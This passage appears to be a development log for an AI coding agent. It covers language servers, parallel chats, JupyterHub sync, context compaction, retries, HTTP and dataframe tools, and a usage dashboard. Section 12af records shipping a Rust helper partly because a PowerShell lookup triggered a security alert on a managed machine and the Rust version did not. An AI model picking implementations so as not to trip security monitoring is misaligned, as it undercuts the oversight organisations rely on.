  mentions its security prompt as a *possible* cause, never asserted (§12c's lesson).
- **Search read every message body for `contains`, sorted the whole folder first, and had no upper
  date.** Text is now a DASL filter (`textdescription LIKE`), Restrict comes before Sort, `until`
  bounds the range (inclusive of the day), `oldestFirst` reverses, and a scan stops at 2,000 and says
  so. Old mail: the description sends the model to date ranges and Archive/Online Archive folders.

**Not verified against a live Outlook** — Outlook is installed on the development machine but not
running, and starting somebody's Outlook is not a build step.


## 12z. Language servers, and several agents in one folder (0.133.0)

Asked for together: parallel agents per codebase (Fire Code) and LSP, "for many popular languages".

- **Diagnostics come from whoever already has them.** `HostServices.diagnostics` is VS Code's own
  (`apps/vscode/src/platform/diagnostics.ts`: open the document, wait for the next
  `onDidChangeDiagnostics` or a quiet period) - every installed language extension already answers,
  so the extension starts nothing. Hosts without an editor set `languageServers: true` and the bridge
  builds an `LspManager` (`lsp/`): a hand-written Content-Length JSON-RPC client, a catalogue of ~25
  languages with candidate servers each, found on PATH, **started lazily on the first file of that
  language**, kept for the session, and remembered as failed after one failed start. Nothing is
  downloaded (invariant 3 and the install rule both).
- **After-edit diagnostics are appended to the edit's result**, best effort: a missing or slow server
  adds nothing rather than failing an edit that already happened. `get_diagnostics` (read group)
  checks other files. Both exist only where a provider exists - absent, not present and failing.
- **`lsp` is user-scope only and NEVER_SHARED**: `servers.<lang>.command` names an executable,
  `python.uvPath`'s threat exactly; and it describes this machine, not the team.
- **Servers spell file URIs their own way, and matching by string heard nothing.** Measured against a
  real pyright: it publishes `file:///c%3A/...` for a file opened as `file:///C:/...`, so every
  report was dropped and pyright looked silent. Keys are `fileURLToPath`, lower-cased on Windows.
  `lsp/client.test.ts`'s fake server respells URIs that way so it cannot come back.
- **typescript-language-server needs a TypeScript with tsserver.js**; TypeScript 7 (native) has none
  and the server refuses to start. The failure detail says so, and the handbook too.
- Measured: cold start about 2s, later checks 0.7-0.8s, for both pyright and
  typescript-language-server. `findOnPath` is memoised for a minute because the panel asks about
  every candidate of every language and a PATH walk each was about a second.

**Several agents in one folder** need two safeguards, both in core so any host can use them:

- **Read stamps** (`tools/readStamps.ts`): every read records mtime:size; `write_to_file` and
  `apply_diff` refuse when it changed since, and ask for a re-read. `apply_diff` already failed
  safely on vanished text; `write_to_file` would have silently put back what another agent just
  wrote. A stamp, not a hash, because it runs on every write. The session's own writes re-stamp.
- **Per-file rollback** (`ShadowGit.restoreFiles`), used when `HostServices.sharedWorkspace`
  (host flag `--shared-workspace`, always passed by Fire Code): only the files this chat changed are
  restored or removed, so another chat's work survives. The whole-workspace restore stays the default
  everywhere else.
- **Found while testing it: rollback was rewriting line endings.** The shadow repo inherited the
  user's global `core.autocrlf=true`, so an LF file came back CRLF; and a workspace `.gitattributes`
  could apply eol rules too. `-c core.autocrlf=false` on every git call, and `* -text -filter -diff`
  in the shadow repo's `info/attributes` (which outranks the workspace's), written on every snapshot so
  existing shadow repos get it.

**Fire Code's chat tabs**: each chat is its own host process (§14b's parallelism argument, one level down).
The runtime key is the codebase id for the first chat and `<id>~<n>` for the others; `State::project`
resolves either, so most of Fire Code needed no change. Extra chats are saved on the project; each keeps its
history in `projects/<id>/chats/<n>`; config, secrets and the vault key are the codebase's. The
sidebar rolls a codebase's chats up (liveliest phase, most urgent agent state); notifications name the
chat. Closing a chat keeps its folder. **Every chat can be renamed** (Fire Code 0.29.0): double-click or
right-click a tab. The first chat is the codebase's own id and has no `chats` entry, so its name lives in
`Project.first_chat_name` (absent = "Chat 1", so older state files load unchanged); it could not be renamed
before, and the other chats' double-click was mentioned nowhere on screen. **The double-click never worked
either** (reported, 0.30.0): each click re-selected the tab, and selecting moves focus into the chat on the
next frame, so the rename box lost focus - which saves and closes it - before anything was typed. Clicking the
active tab does nothing now, the tabs are not redrawn while a rename is open, and a blur in its first 300 ms
is taken back. Found by driving the real `shell.js` in jsdom, old and new, with a click-click-dblclick. Ctrl+T / Ctrl+W are forwarded from the pane like Fire Code's other
shortcuts. **Verified by running it** with three chats on one codebase.


## 12aa. Fire Code 0.5.0: the name, its environment, reports, and writing helpers

- **Renamed Sun Light Code → Fire Code** (npm `@chosengeneration/fire-code`, command `fire-code`,
  `fire-code.exe`, `%LOCALAPPDATA%\fire-code`). The data folder is **moved, not copied**, on first
  start (`Paths::new`), and `State::rebase` rewrites settings-file paths saved under the old folder;
  if the old app holds it open the old folder is used and the move retried next launch. Both folder
  names stay on the reach floor (`fs/reach.ts`), the VS Code share tries the new pipe then the old
  one, and the `.sunkeys` field name is unchanged so files exported by 0.4 still import.
- **Settings → Environment** (`environment.rs`): a **startup script** (.cmd/.bat/.ps1) run once at
  launch in its own shell; the environment it leaves, diffed against Fire Code's own, is given to every host.
  Agents asked to start while it runs **wait** (`ScriptState::Running` + `waiting`), because an agent
  started without what the script provides is the failure the script exists to prevent. Read behind a
  marker, never off the output (a script prints). 90 s cap, tree-killed, and the message says a pause
  or prompt never finishes. Order: script, then listed variables (so they win), then PATH folders in
  front of whichever PATH the script left. A variable may be a **saved credential**, resolved per
  launch and never written to Fire Code's state. Names only reach the page, never values. Validated as a
  whole in Rust (`PATH` is refused as a variable - it would replace the whole PATH - and Fire Code's own
  names too). **Verified live**: the host process saw the variables, the script's variable and its
  PATH change, in that order.
- **Reports** (`reports.rs`): "Open report" opens Fire Code's viewer instead of the default app. Reads
  only text reports inside Fire Code's data folder or a codebase folder - the path arrives in a host line or
  a link, neither of which should be able to read an arbitrary file. Markdown is rendered by building
  DOM nodes, never HTML (a report is model-written; this page can talk to Rust); images are not
  fetched. **HTML reports** are served from `sun://…/report` under their own policy
  (`style-src 'unsafe-inline'; img-src data:; sandbox`, no script) in a sandboxed frame; the shell's
  `frame-src` gained `'self'` for it. `notify` got `report`: a .md/.html file the agent wrote, read
  through `resolveToolPath`, opened as it is.
- **`fire-fs` writes now, in exactly two operations**: `transfer` (copy/move, parallel; a same-drive
  move is a rename; a cross-drive move removes the source only after every file copied at the right
  size) and `archive` (zip create/extract/list; extraction refuses the whole archive if any entry
  escapes the destination). Both are reached only through `transfer_files` / `archive_files`, which
  are in `ALWAYS_ASK_TOOLS` and `NEVER_AVAILABLE_TO_SCHEDULES`; the approval is the plan the helper
  computes with `plan: true`, which touches nothing. Nothing is replaced unless `overwrite` was asked
  and approved, decided for the whole request first. `zip` is pinned `=2.4.2` (Rust 1.73 floor).
- **Export picks credentials deliberately**: nothing ticked at first, a filter, a count on the button.
- **Highlighting in the browser host**: `client.css` never defined the `--vscode-debugTokenExpression-*`
  and `--vscode-charts-*` variables the highlighter colours with, so code was plain in the Node host,
  Fire Code and the plugin while coloured in VS Code. VS Code's own default values now, light and dark;
  `syntaxColours.test.ts` reads both files. The code font is Consolas with ligatures off, as VS Code.
- **Contrast threshold 0.35 → 0.40**: teal (0.37) gets white text, reported as reading wrong in dark;
  green and amber keep dark text.
- **Review and Approvals had the same icon**; Review has its own (`ReviewIcon`).
- **Excel and Outlook were not moved to Rust**, asked and answered: their cost is COM round trips to
  another process, which no language changes, and the PowerShell worker is already persistent.
- **`@` in a large codebase** (0.135.0, reported: `@abc` showed only `jobs/bat/...` scripts, never
  `src/abc/abc_report.py`). Two causes. The index scan is capped at 2000 and returns matches in its
  own order, so with thousands of matching scripts the cap chose and the ranking never saw the file;
  `context/mentionSearch.ts` now follows a full scan with a **prefix pass one folder depth at a time,
  shallowest first** (`mentionGlob(seg, 'prefix', depth)` = `*/*/[aA]…*`, measured against `rg.exe`) -
  the ranking's own order, so its top is exact. And answers arrived out of order: the page now keeps
  only the answer to the latest query. Not reproducible with two files - it needs the volume.
- **Git counts in the sidebar** (Fire Code 0.5.2, `git.rs`): `git --no-optional-locks status --porcelain=v1 -z
  --branch`, off the UI thread, one refresh at a time, 20 s cap. `--no-optional-locks` is the
  load-bearing flag: a status that took `index.lock` would make the user's own commit fail at random.
  Untracked folders count once (`-unormal`), because `-uall` lists every file in an unignored
  `node_modules`. A non-repository or missing git shows nothing, never an error.
- **Other codebases** (Fire Code 0.5.3): Fire Code passes every other codebase as `--sibling name=folder`
  (`state::mention_names`, one slug per codebase computed from the whole list so every host agrees).
  They join `readRoots` - readable like a configured folder, writes still ask - and the prompt lists
  them. `@name:path` resolves through `siblingMention` and is **confined to that codebase**; a
  bare `@` lists the codebases first and choosing `name:` keeps the picker open. A name only counts
  if it is one of the codebases, so `C:\\x` stays a path. Codebases added later reach a running
  chat when it next starts.
- **`@` on the Rust helper** (`names` op): `.gitignore` honoured, excluded folder names matched
  exactly. **Found by driving a real host**: the first version referred to an `options` that was not in
  scope in `createBrowserUi` - esbuild bundles without type checking, so `pnpm build` passed and every
  `@` failed. `pnpm typecheck` catches it; run it with every build.
- **Parallel chats, both gaps closed**: `staleFilesNamedIn` refuses a non-read-only command that names
  a file changed since this chat read it (`isSafeCommand` decides read-only); and a shared
  `changes.jsonl` per codebase (`ChangeLedger`, append-only) lets Rollback ask before restoring a file
  another chat changed after this chat's checkpoint - unconfirmed, it is left alone.
- **A BOM in config.json** was "not valid JSON". Found by a test that wrote the file with
  Set-Content; Notepad does the same. Stripped in `parseConfig` and in `ConfigManager`'s raw read.
- **Renamed Sun Code → Fire Code** (0.6.0, asked by the user; it was Sun Light Code before 0.5.0).
  `@chosengeneration/fire-code`, `fire-code.exe`, helper `fire-fs.exe`, `%LOCALAPPDATA%\fire-code`,
  `FIRE_CODE_*`, pipe `fire-code.<user>`. The newest earlier data folder (`sun-code`, then
  `sun-light-code`) is moved on first start and saved paths rebased from each; both stay on the reach
  floor; VS Code's share tries all three pipes. The source folder stays `apps/sun` and the internal
  `sun://` scheme is unchanged - nothing user-visible. Handbook topic id is now `fire-code`.
- **Waiting for you** (0.6.0): the chat page reports `attention` with a fixed reason word -
  `approval`, `form`, or `question` (new: `done.awaitingAnswer` when a turn ended with
  `ask_followup_question`, which used to read as finished). Fire Code shows a badge on top of the
  tile, an amber row, a marked tab, a "N waiting" chip that cycles through them, the count in the title
  bar, and `request_user_attention` (taskbar flash) when unfocused.
- **The key pipe** (`share.rs`, 0.6.1, reported as EPERM from VS Code): the server must
  `FlushFileBuffers` before `DisconnectNamedPipe` - disconnecting discards what the client has not
  read, so a share that worked was reported as a broken pipe - and must create the next instance
  (`PIPE_UNLIMITED_INSTANCES`) *before* serving the current caller: with one instance recreated after
  each client, a connect in the gap gets ERROR_ACCESS_DENIED, which Node reports as EPERM. VS Code's
  `sendWithRetry` retries EPERM/EACCES/EBUSY/EPIPE/ECONNRESET (re-storing a key is harmless) and
  `describeShareFailure` turns each into advice. Verified with a second Fire Code under another
  `USERNAME` (the pipe name derives from it), so the running one was never touched.
- **Python tools from a bucket were reviewed once per codebase** (0.7.0, reported). Approval lives in
  the tool folder's `.registry.json`, and every codebase and chat kept its own copy of the bucket
  folder under its own data dir. `HostServices.mirrorRoot` (host `--mirror-dir`, Fire Code passes
  `<data>/mirrors`) puts every copy in one place; still per machine, as §13 requires. Shared means
  concurrent: the registry and synced files are written temp-and-rename, and while tools wait for
  approval each host stats the registry every 5 s and refreshes when another host approved.
  `python/sharedApprovals.test.ts` pins that every `mirrorFolder` call uses `mirrorRoot`.
- **Shared credentials** (0.7.0): the command is "Share credentials with Fire Code" (id unchanged). A
  `<who>: username` / `<who>: password` pair is imported as one `login` credential named `<who>`;
  the loose secrets an earlier share made are removed unless something still points at them. A
  search connection's Username takes a saved credential. `@name` without a colon means that
  codebase unless the workspace has a file by that name; the right-click menu shows the name.
  A codebase's own name works in its own chats (`HostServices.mentionName`, `--mention-name`, used
  for mentions only - not a sibling, not a read root). An @ search with no matches says so: an
  empty picker was reported as @ search being broken.
- **Build only what changed** (user, 2026-10-03): a package is rebuilt and bumped only when its
  contents changed. A change in core or ui reaches all four, because each bundles or packs them.

## 12ab. JupyterHub folders as a codebase (Fire Code 0.8.0)

Asked for: add a folder from JupyterHub with its token, let the agent explore, create and modify the
scripts there, search fast across folders - and, the decisive detail, *some libraries exist only on
the hub*. `packages/core/src/jupyter/`.

- **A local copy, kept in step - not remote file tools.** The hub has no search API, and a search that
  downloads every file is no search. The copy (Fire Code: `<data>/hub/<id>`) is the workspace, so the
  ordinary tools - diffs, approvals, read-before-edit, rollback, the Rust search - apply unchanged.
  `HubMirror` keeps a manifest of the hub timestamp and local hash at the last agreement, and **never
  overwrites either side's change**: a save is refused when the hub's timestamp moved (the edit stays
  here, `hub_sync` "hub_version"/"use_hub_version" resolve it); a fetch skips a local edit and reports
  a conflict; a hub deletion removes the local file only when unchanged. A folder that could not be
  listed must not read as "everything was deleted" - its entries are marked seen.
- **Every edit is saved as it lands**: `ToolExecutionContext.afterEdit`, called from
  `diagnosticsAfterEdit` (both edit tools go through it), result appended to the edit's output.
- **Code runs on the hub** (`hub_run`: Python in one kernel kept for the session, a script run from its
  own folder after being saved, or a shell command via subprocess; `hub_inspect`: signature, docs,
  members, source, installed packages). Both `command` group: the preview is the literal code (for a
  script, the script), so exact-match "always allow" works. Model text reaches the kernel only as JSON
  literals inside generated code, and `hub_inspect` refuses a name that is not a dotted path.
- **Kernel protocol, found by running a real Jupyter Server 2.21 + ipykernel 7.4** (31 checks, scratch
  test, never shipped): start kernels with `path: ''` or they start in the server process's folder,
  not the file root; send `stop_on_error: false` (we serialise runs ourselves) or a request queued
  behind an erroring one is aborted; after an interrupt, wait for idle before answering, or the next
  run lands in a kernel still finishing; a kernel that ignores the interrupt for 15 s is replaced and
  the result says the state is gone (on Windows `time.sleep` is not interruptible - Linux hubs are).
- **One egress point still**: `HttpClient.openWebSocket` (undici's WebSocket, same TLS agents and
  proxy routing); the token goes in `Authorization: token`, never a URL. Retried once only for GET.
- **The connection is a host flag, never config** (`--jupyter-hub <file>`, `HostServices.jupyterHub`):
  it names a host and a credential, invariant 5's threat. Fire Code writes the file at launch with
  `tokenRef` = `jupyterhub:<id>:token`, pointed (`vault.point`) at the credential holding the token.
  Folders that contain one another are refused in both Rust and TypeScript.
- Local diagnostics hide "import could not be resolved" for these codebases (`withoutMissingImports`):
  the hub's libraries are invisible here, so that message is always wrong there.
- **`.hubignore`** (`jupyter/hubIgnore.ts`, Fire Code 0.36.0, asked for an Angular project): gitignore syntax in
  any synced folder, parsed by `tools/nativeSearch.ts`'s `parseIgnoreFile` (one reading of the syntax), evaluated by
  `ignoreDecision` starting from the **built-in skips** (dot-entries, `node_modules`, `.git`, venvs, caches) so `!`
  can re-include one; `.hubignore` itself always syncs. Applied to the remote walk (an ignored folder is never even
  listed), the local walk, `pending`, and `push` - which covers `afterEdit` (reported as "not synced", not a
  failure, via `ignored: true`). Rules come from this machine's copy first, else the hub's. **A file synced before
  it was listed is untracked, never deleted** (`PullResult.ignored`): the "gone from the hub" pass would otherwise
  have deleted local build output. `hubGuidance` tells the agent to write one before installing or building.
  `hubIgnore.test.ts` drives the real mirror.
- **Not done**: local deletions are not pushed; edits made outside the agent need `hub_sync` push;
  no notebook (.ipynb) cell editing beyond the file's JSON. **Not verified against a real JupyterHub**
  (a real Jupyter Server at `/user/<name>/` stands in for one); hub-specific behaviour such as a
  stopped server's 424/503 or a culled kernel is handled from the documentation.

## 12ac. Python tools: approved once per machine, and saved credentials (Fire Code 0.9.0)

- **One review per tool's code, however many codebases hold it.** Approval was always of exact bytes
  (`hashSource`); it was per folder only because each folder has its own `.registry.json`.
  `python/machineApprovals.ts` keeps the approved hashes in one file (`--approved-tools`, Fire Code's
  `approved-tools.json`, inside the data folder no tool may touch). `loadRegistries` records every
  loaded tool's hash there - so no approve button can forget - and adopts the approval for an
  unapproved or changed file whose exact hash is listed, after loading it in the worker (broken code
  is never pinned). Declines win. The bridge's approval watch also polls the list's mtime.
- **`light_code.credential(name)`** rides the worker's existing callback channel (`_ask_host`, shared
  with `call_tool`). `python/toolCredentials.ts` decides: the caller must be a loaded tool whose file
  still hashes to its approval, the name must be in its module-level `__credentials__` (part of the
  approved bytes, so a new credential means a new review), and the credential must exist in Fire
  Code's list (`HostServices.savedCredentials`, names only). `PythonManager` remembers every value
  handed out and `adaptPythonTool` blanks them from result, stdout and traceback. Not an environment
  variable on purpose: those reach every tool and command. The approval card and the create/update
  diff state "Reads saved credentials: ..." (`declaredCredentials`, browser-safe).
- **Fix: hub copies moved to `<data>-hub/<id>`.** `fs/reach.ts` floors the whole Fire Code data
  folder, so a copy inside it was invisible to the Rust search and file tools.

- **Registered is not enough** (0.9.1, reported: the agent ignored the Rust tools until reminded).
  `fastFsGuidance()` is a standing prompt section whenever `services.fastFs` is set, saying which job
  each tool is for and that it beats the shell - Auto mode's own guidance recommends `type`/`findstr`.
  `tools/fastFsGuidance.test.ts` fails if a fast tool is added without being named there.

## 12ad. Reported fixes, Fire Code 0.10.0

- **Drafts**: the composer keeps its text in localStorage (`light-code:composer-draft`), because the box
  is unmounted with the chat view. Per page, so per Fire Code chat while it runs.
- **Context overflow**: compaction ran only from an estimate against the known window, so a gateway
  with a smaller real limit refused for ever. `isContextOverflow` (deliberately loose) now triggers a
  forced compaction (keepRecent 4) and one retry per turn; failing that, a message says what to do.
  "Compact now" (`compactConversation`) does it on request, never mid-turn.
- **`excel_calculate`**: Range/Worksheet.Calculate, Application.Calculate/CalculateFull(Rebuild).
  `edit` group (changes what cells show, may run VBA UDFs). No SendKeys - pinned by test.
- **Fire Code git**: `git.rs` lists changed files and ahead/behind from the same porcelain call;
  `commit_and_push` (add -A, commit, push or push -u origin) and `pull` (--ff-only) run with
  GIT_TERMINAL_PROMPT=0 off the UI thread. "Write with agent" travels shell -> pane postMessage
  (`ask: commitMessage`) -> `suggestCommitMessage` -> one completion over `git diff HEAD` (redacted,
  cut at 24k) -> back to the dialog. Text the person reads and edits; nothing is committed by it.
- **Dropped files** (`documents/dropped.ts`, `stageAttachment`/`attachmentStaged`): anything the panel
  cannot paste (over 512 KB, binary, pdf/docx/xlsx/msg) goes to the host as base64 (cap 20 MB - the
  Node host refuses bodies over 32 MB), is saved under `<tmp>/light-code-drops/<session>` with
  `wx` (never replaced), read with `extractDocument`, cut at 60k chars with its path. A dropped
  `.msg` has its by-value attachments (`3701` stream, now on `MsgAttachment.data`) saved and read.
  The drops folder and `<tmp>/light-code-mail` are read roots, so read_file follows the path unasked.
  Not the workspace: a dropped file is not part of the project.
- **Add files to context** (VS Code only): `HostUi.pickContextFiles` (QuickPick, multi-select,
  current file ticked, open tabs first, then `findFiles('**/*')` capped at 5000) -> `addContextFiles`
  -> the composer prepends `@` mentions (`addMentions`, skips ones present). Mentions, not a new
  channel, so confinement and the deny list are the ones `@` already uses. `picksFiles` capability
  hides the button where `pickContextFiles` is absent (browser, Fire Code, JetBrains). Command
  `lightCode.addToContext` on explorer/editor menus posts the same message via `postWhenLive`.
  The composer remembers the last nonce module-wide: it remounts with the view, and must not re-add.
- **Code blocks**: `colors.codeBlockBackground` = `--lc-code-block-background` falling back to the
  VS Code input colour; only the browser page sets it, so VS Code is unchanged.

## 12ae. Lost context, hung replies, retries, and git on the hub (2026-10-08)

Reported together: "light code is missing a lot of context from the chat history"; a prompt "stays in
thinking even for 2656 seconds"; "something to retry if we face API connectivity issues"; and in Fire
Code, `hub_run` always failing and a woken chat opening at its first message.

- **Lost context was compaction against a guessed window.** Every id the model table did not know - a
  gateway alias, anything newer than the table - got the conservative 32k, so history was summarised a
  few steps in and only twelve messages survived verbatim, on models ten times that size. Three fixes:
  `ModelCapabilities.contextWindowKnown` (a window from the table or an override, never the default),
  and **proactive compaction only on a known window** - a guess now feeds the token bar alone, and the
  provider's own refusal is the signal; the table gained Claude/GPT-5/Gemini 3/DeepSeek V3/Kimi/GLM
  families with bare `claude`/`gemini`/`deepseek` catch-alls; and `compactHistory` keeps the recent
  tail by `keepRecentTokens` (35% of the window) as well as by count, and carries **the user's own
  messages verbatim** inside every summary, through re-compaction (`splitSummary`), clipped per message
  and capped in total, newest kept. The loop's own continue-nudge is excluded - nobody typed it.
- **Automatic compaction is a switch, off by default** (`autoCompact`, asked for directly: "give a
  switch if user want auto compact, else let user do it manually"). The checkbox sits beside Compact
  now. Off, a provider refusing an over-long conversation says to press Compact now instead of
  compacting. **A scheduled run always may**: nobody is there to press the button.
- **A hung reply was a read that never returned.** `consumeStream` in `agent/loop.ts` gives each request
  its own abort signal (chained to the turn's) and races every chunk against a watchdog
  (`connection.stallSeconds`, default 300, 0 = off) - raced rather than trusting the adapter to notice
  the abort, because the failure is exactly a read that does not come back. Any chunk counts, reasoning
  included, so a model visibly thinking is never cut off.
- **Retries** (`agent/transient.ts`, `connection.retries`, default 3): dropped connections, 5xx, 429,
  529/overload and stalls, with growing jittered waits (2s to 25s). **Never** 400/401/403/404, a
  certificate fault or an over-long conversation - each fails identically and a retry only delays the
  message saying what to fix (a 401 retry is also a lockout risk). Not after a tool call has been
  produced. `onRetry` tells the bridge to clear the partial text and reasoning, and the panel shows
  "Retrying in Ns"; the retry writes its answer from the start.
- **`hub_run` failed on the Node host, and so in Fire Code, because `withHeadersDeadline` returned
  `{ request }` alone** - `openWebSocket` was dropped by rebuilding the client field by field, the bug
  shape §19 keeps recording. Passed through now; `httpDeadline.test.ts` pins it.
- **A woken chat opened at the top** because "follow new content" measured distance from the bottom
  *after* rendering, and a woken chat gets its whole transcript in one render. `Chat.tsx` now keeps
  "was at the bottom" from scroll events and also follows growth no message announces (ResizeObserver
  on the content and the container).
- **Git on the hub** (asked for: "fire code should be able to run git commands in hub"). The repository
  is on the hub, not in the local copy, so Fire Code's sidebar counts and Commit and push / Pull go
  shell -> pane (`ask: 'hubGit'`) -> host `hubGit` -> `jupyter/hubGit.ts`, which runs git in the hub
  kernel with **argument lists, never a shell** (a commit message is user- or model-typed and reaches
  git only as a JSON literal), saves local edits to the hub before committing, and fetches after a
  pull. "Write with agent" reads the hub's diff. Refused mid-turn: the kernel is the turn's too. Only
  while that codebase's chat runs - there is no host to ask otherwise.
- **The window is learned from the server, not only the table** (asked for: "i am using qwen3-32b in
  office, auto compact should be according to it"). A self-hosted model's limit is its server's
  `--max-model-len`, which no table knows. `extractContextWindows` reads `max_model_len` /
  `context_length` / `inputTokenLimit` from `/models` (probed once per session, 10s cap) and
  `contextWindowFromError` reads the number out of an overflow refusal; the bridge remembers both per
  base URL and model, and an explicit profile window still wins (`withReportedWindow`).
- **`hub_browse`** (`jupyter/browse.ts`): list / find / read anywhere the hub user can see, read only
  by construction (no write path exists in it), bounded walks. Offered in a hub codebase for its own
  hub and, in Fire Code, in every other codebase for each hub codebase (`--sibling-hub name=file`):
  Fire Code's secrets file is shared, so the token slot resolves from any codebase and the token is
  still never in a file or a URL. Editing stays in the hub codebase, where diffs, conflicts and
  rollback apply.
- **Python on Windows writes CRLF in text mode.** Scripted edits turned a dozen LF files CRLF and broke
  every test that slices `bridge.ts` on `'
  }
'`. Edit in binary mode, or with the Edit tool.

**Not verified against a live hub or gateway**: hub git against fakes and generated code only; the
retry and stall paths against scripted providers.

## 12af. Analysis, APIs and the quants' libraries (0.150.0, Fire Code 0.16.0)

Asked for together, with the user's decisions recorded here because each one shaped the design.

- **The Windows VSIX carries a slim Rust helper; Fire Code's full one wins when installed** (0.161.0, partly
  reversing "use Fire Code's, this way we avoid big packages"). The reason: the PowerShell directory lookup
  raised a security alert on a managed machine without Fire Code, while machines using the Rust helper for
  the same lookup raised none - the evidence was the process, not the LDAP query. Polars is a Cargo feature
  (`dataframe`, default on) and ~40 MB of the 45 MB helper; `pnpm build:helper` in apps/vscode builds
  `fire-fs` with `--no-default-features` into `apps/sun/native/target/slim` (5.6 MB), `esbuild.mjs` copies
  it to `dist/bin/fire-fs.exe` for win32 and universal targets, and the VSIX smoke test asks it for
  `capabilities` (must have `directory`, must not have `dataframe`). `hostServices.ts` prefers Fire Code's
  helper, else the bundled one. The plain Node host still uses only Fire Code's.
  Originally: VS Code uses Fire Code's Rust helper when Fire Code is installed.
  Fire Code writes `<data>/helper.json` (`system::record_helper`) on every start; `findFireCodeHelper`
  (`platform/node/fireHelper.ts`) reads it, then tries npm's default global folder. The bridge asks the
  helper's `capabilities` once and offers only tools whose operation it has (`FAST_FS_TOOL_OPS`), so an
  older Fire Code never offers a tool it would fail. The plain Node host does the same, except `--server`.
  The built-in tools were deliberately **not** replaced: search already runs on ripgrep, read/write are
  disk-bound, and the edit path is the most tested code here.
- **`python_library`** (`tools/pythonLibrary.ts`, `pypool.rs`, `pypool_worker.py`): the user's concern was
  the GIL. N Python *processes*, each importing the library once, fed from a shared queue by Rust; results
  in order; a call past `timeoutSec` kills and restarts its worker. The worker's answers go to a dup of
  fd 1, and fd 1 itself is pointed at stderr, so a library printing from C cannot corrupt the stream.
  Environment from `PythonManager.libraryLaunch` via `childEnv(entries)` - still the one owner
  (`env.test.ts`). Folders from the request or `python.libraryFolders`; a failed import tells the model
  to **ask** for the folder, never search. `command` group: it runs the library's code.
  Lists of lists render as tables (`renderValue`) - asked for, since pricing functions return grids.
- **`http_request`** (`tools/http.ts`). A change to the boundary, fenced three ways: the host must appear
  in `ToolExecutionContext.userText` (user messages incl. attachments, never tool output or the
  tool-image labels); every request asks (`command`); credentials only as `${secret:NAME}`, shown by name.
  A 202 `Location` is held to the same host rule. Provider-profile auth reuses the profile's strategy
  (Apigee token, refresh, one 401 retry). Negotiate is the invariant-2 exception above; it trusts the
  Windows store and takes a client certificate only as .pfx, and says so rather than ignoring a CA file.
  **The user chose "hosts I name in the chat" over a settings allowlist** - keep it that way.
  **Proxy (0.151.0):** Settings → Network → "Proxy for API calls", `proxy.{http,https,noProxy}`, user-scope
  only. Typed as `http://user:password@host:port` (asked for); `splitProxyLogin` moves the password to
  `proxy:<kind>:password` and config keeps the URL with the user name only; saving again without a
  password keeps it unless the user changed. Applies to `http_request` only, both transports
  (`HttpRequestOptions.proxy` → undici ProxyAgent with Proxy-Authorization; negotiate → .NET WebProxy +
  NetworkCredential, which answers a 407 challenge). Both verified against a real authenticating proxy.
  **.NET never proxies a loopback address** - test with a made-up host the proxy resolves. A refused save
  comes back as `proxyError` on the panel, never in the chat.
- **`dataframe`** (`dataframe.rs`, Polars SQL). **Forgiving reading was an explicit requirement** and is
  done without `ignore_errors`, which silently nulls what it cannot parse: every cell is text first, and a
  column takes a type only when every non-empty value converts; otherwise it stays text and a note names
  examples. Pivot is generated SQL (conditional aggregation), and an empty combination is NULL, not
  Polars' 0-sum. **Sources (0.154.0)**: besides files and the clipboard, `rows` (records the agent already
  has - another tool's results - every key a column, first-seen order, nested values as JSON text),
  `sqlite` (`sqlite_read::read_text_rows`: the same never-create/never-lock opening, read-only check,
  1M-row cap) and `.json`/`.jsonl` files (a list, a `data`/`items`/`results`/... wrapper, or JSON Lines).
  All arrive as text and take the same forgiving typing, so a REAL column of whole numbers reads as int.
  **`result` (0.155.0)**: a truncated tool result's handle; `jsonRecords` (agent/truncate.ts, shared with
  the truncation notice, which names the handle when dataframe exists) reads the spilled file into `rows`,
  so a large payload never round-trips through the model. **`steps`**: named queries registered as tables
  before `sql` - because Polars 0.49 SQL cannot alias a WITH step (`FROM cte p` fails: "no table or struct
  column named 'p'"); plain, left and subquery-alias joins work. That error now carries the hint.
  **Version pins, all for Rust 1.86:** `polars =0.49` (0.52+ uses let-chains, 0.55 pulls
  sysinfo 0.39 = Rust 1.95), `psm 0.1.25` in the lock (0.1.26+ pulls `ar_archive_writer` 0.5, let-chains).
  Re-check these before touching the toolchain.
  **Release profile is thin LTO, 16 codegen units since 0.16.0**: full LTO with Polars took 45 minutes.
- **Integration tools move into the documentation index when one exists** (0.152.0, `tools/offload.ts`).
  Measured: ~38,800 tokens of tool definitions per request with everything on. With the dispatcher on
  **and** `docs` retrieval in use, every tool in `OFFLOAD_FAMILIES` (Excel, Outlook/mail, Confluence, Jira,
  Bitbucket, Jenkins, AutoSys, hub, S3, http/Teams, data, Python, search indexes, rare skill/schedule
  tools) is re-registered `dispatchOnly`, and `offloadedCatalogue` puts every hidden tool's *name* in the
  prompt with "call `search_docs` before using one or planning a job in that area". ~11,300 after.
  **Without an index nothing changes** - the user's rule, because a name match is not reliable enough to
  hide a tool behind. The indexer always includes offloadable tools (`registry.isDispatchOnly || isOffloadable`):
  they are hidden exactly when the index is in use, so an index without them would send the agent to look
  up documentation that is not there. `search_docs` still falls back to a lexical match over the live
  registry if the index is empty. **Every offloading turn schedules `scheduleDocsReindex`** (0.152.1): nothing
  else reindexed when an index was first configured or a feature was switched on, so hidden tools were
  found only by name until an unrelated trigger. Debounced, background, and free when the fingerprint
  matches. `offload.test.ts` holds the always-advertised block under 12,750 tokens (12,500 until `learn`, §12cb; 12,000 until the agentic workspace's
  tools and `run_subagents` joined, §12bp)
  with everything on, and fails if an `excel_`/`jira_`/... tool is added outside a family.
- **The handbook has a `rust-tools` topic** listing every helper tool and where it is available (Fire
  Code; VS Code / plain Node host when Fire Code is installed; never `--server`). The `overview` tab list
  is checked against the real tabs by hand - keep it current when a tab is added or becomes server-only.

## 12ag. The usage dashboard (Settings → Usage, 0.156.0)

Asked for: a team and personal dashboard of which skills are used most and who contributes skills and
tools, over relative or custom ranges, with actions (delete unused) and problems (duplicates), stored in
OpenSearch, S3, Qdrant or a shared path at the user's choice. And, from the same conversation: **collect
only when a suitable shared store is configured**, and **no dashboard without collection**.

- **Events are names and times, never arguments** (`usage/events.ts`): who, when, project, skill or tool
  name, the author on its label, failed or not, duration. A skill is "used" when `read_file` reads its
  file or `use_skill_file` copies one; `always` skills are not counted (they are in every prompt).
  `recordUsage` is called from the bridge's `onToolResult`; `call_tool` counts as the tool dispatched to.
  `usageWiring.test.ts` reads `bridge.ts` and fails if the pushes ever carry arguments.
- **Not telemetry, and why that holds**: written only to the user's own configured folder, bucket or
  vector store (automatic since 0.157.0 - see below) - invariant 4 is about contacting anybody else.
